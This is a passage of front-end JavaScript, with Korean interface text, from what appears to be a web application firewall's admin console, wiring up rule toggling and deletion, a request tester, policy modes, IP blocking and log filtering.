    const nr = { ...r };
    if (act === 'toggle') nr.enabled = ev.target.checked;
    else if (act === 'mode') nr.mode = ev.target.value;
    else return;
    try {
      await saveRule(nr, false);
      toast(`룰 ${r.id}: ${act === 'toggle' ? (nr.enabled ? '사용' : '중지') : '모드 ' + RMODE[nr.mode]} — 즉시 적용됨`);
    } catch (e) { toast(e.message, true); renderRules(); }
  });
  $('#tRuleList tbody').addEventListener('click', async (ev) => {
    const b = ev.target.closest('button[data-act]');
    if (!b) return;
    const id = Number(b.closest('tr').dataset.id);
    const r = state.rules.find((x) => x.id === id);
    if (b.dataset.act === 'edit') openRuleEditor(r);
    if (b.dataset.act === 'del' && confirm(`룰 ${id} "${r.name}" 을(를) 삭제할까요?\n일시적으로 끄려면 삭제 대신 "사용" 스위치를 끄세요.`)) {
      try { await api('DELETE', '/api/rules/' + id); await loadRules(); toast(`룰 ${id} 삭제`); } catch (e) { toast(e.message, true); }
    }
  });

  // 테스터
  renderSamples();
  $('#samples').addEventListener('click', (ev) => {
    const b = ev.target.closest('button[data-sample]');
    if (!b) return;
    const s = SAMPLES[b.dataset.sample];
    $('#tMethod').value = s.m; $('#tURI').value = s.u; $('#tHeaders').value = s.h; $('#tBody').value = s.b;
    runTest().catch((e) => toast(e.message, true));
  });
  $('#tRun').addEventListener('click', () => runTest().catch((e) => toast(e.message, true)));

  // 정책
  $('#pModes').addEventListener('click', (ev) => { const b = ev.target.closest('button[data-mode]'); if (b) setMode(b.dataset.mode).catch((e) => toast(e.message, true)); });
  $('#policyForm').addEventListener('submit', async (ev) => {
    ev.preventDefault();
    try { await savePolicy({}); $('#pMsg').textContent = '저장됨 — 즉시 적용'; toast('정책 저장 — 즉시 적용됨'); }
    catch (e) { $('#pMsg').textContent = ''; toast(e.message, true); }
  });

  // 문서 전체 위임: 차단/해제, IP 필터, 룰 편집, 닫기
  document.addEventListener('click', async (ev) => {
    const t = ev.target.closest('[data-block],[data-unblock],[data-ipfilter],[data-editrule],[data-rule],[data-close]');
    if (!t) return;
    try {
      if (t.dataset.block) { await ipAction(t.dataset.block, 'add'); $('#drawer').classList.add('hidden'); }
      else if (t.dataset.unblock) { await ipAction(t.dataset.unblock, 'remove'); $('#drawer').classList.add('hidden'); }
      else if (t.dataset.ipfilter) {
        ev.preventDefault();
        $('#drawer').classList.add('hidden');
        for (const s of ['#fAction', '#fCat', '#fQ']) $(s).value = '';
        $('#fIP').value = t.dataset.ipfilter;
        if (state.view === 'logs') loadLogs(); else location.hash = '#logs';
      } else if (t.dataset.rule) {
        for (const s of ['#fAction', '#fCat', '#fIP']) $(s).value = '';
        $('#fQ').value = t.dataset.rule === 'IP' ? '' : 'rule:' + t.dataset.rule;
        location.hash = '#logs';
      } else if (t.dataset.editrule) {
        ev.preventDefault();
        $('#drawer').classList.add('hidden');
        if (!state.rules.length) state.rules = await api('GET', '/api/rules');
        const r = state.rules.find((x) => x.id === Number(t.dataset.editrule));
        if (r) openRuleEditor(r);
      } else if (t.hasAttribute('data-close')) {
        t.closest('.drawer,.modal').classList.add('hidden');
      }
    } catch (e) { toast(e.message, true); }
  });
  for (const id of ['#drawer', '#modal']) $(id).addEventListener('click', (ev) => { if (ev.target === ev.currentTarget) ev.currentTarget.classList.add('hidden'); });
  document.addEventListener('keydown', (ev) => { if (ev.key === 'Escape') { $('#drawer').classList.add('hidden'); $('#modal').classList.add('hidden'); } });
}

async function boot() {
  bind();
  try {
    const me = await api('GET', '/api/me');
    if (me.must_change) showScreen('pwchange'); else await enterApp();
  } catch { /* api() 가 로그인 화면을 띄운다 */ }
}
boot();
